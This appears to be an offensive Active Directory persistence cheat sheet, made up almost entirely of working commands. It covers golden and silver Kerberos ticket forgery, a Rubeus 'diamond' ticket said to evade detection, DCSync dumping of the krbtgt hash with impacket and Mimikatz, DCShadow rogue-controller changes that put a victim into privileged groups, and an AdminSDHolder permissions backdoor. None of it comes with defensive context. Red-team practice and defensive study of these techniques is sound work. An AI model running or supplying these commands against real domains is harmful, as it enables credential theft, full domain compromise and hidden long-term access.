# Persistence

### Golden Ticket (krbtgt forge)

```bash
# Requires krbtgt NT hash (from DCSync)
impacket-ticketer -nthash <krbtgt-NT> -domain-sid S-1-5-21-... -domain corp.local Administrator
KRB5CCNAME=Administrator.ccache impacket-psexec -k -no-pass dc.corp.local
```

### Silver Ticket (per-service forge)

```bash
# Forge TGS for a specific service using its account hash
impacket-ticketer -nthash <svc-NT> -domain-sid <SID> -domain corp.local \
  -spn cifs/server.corp.local Administrator
```

### Diamond / Sapphire Ticket (modern, evades MDI on krbtgt)

```bash
# Diamond — modify legitimate TGT in-flight (no krbtgt hash on wire)
Rubeus.exe diamond /tgtdeleg /ticketuser:Administrator /ticketuserid:500 /groups:512
```

### DCSync

```bash
impacket-secretsdump -just-dc-user 'corp/krbtgt' corp/admin@dc -hashes :<hash>
# In-memory PowerShell variant (Mimikatz)
Invoke-Mimikatz -Command '"lsadump::dcsync /user:krbtgt"'
```

### DCShadow (register rogue DC, push changes)

```
mimikatz # !+
mimikatz # !processtoken
mimikatz # lsadump::dcshadow /object:CN=victim,... /attribute:primaryGroupID /value:519
mimikatz # lsadump::dcshadow /push
```

### AdminSDHolder

Add ACE granting your account `GenericAll` on `CN=AdminSDHolder,CN=System,DC=corp,DC=local`. SDProp propagates to all protected groups every 60 minutes.

---
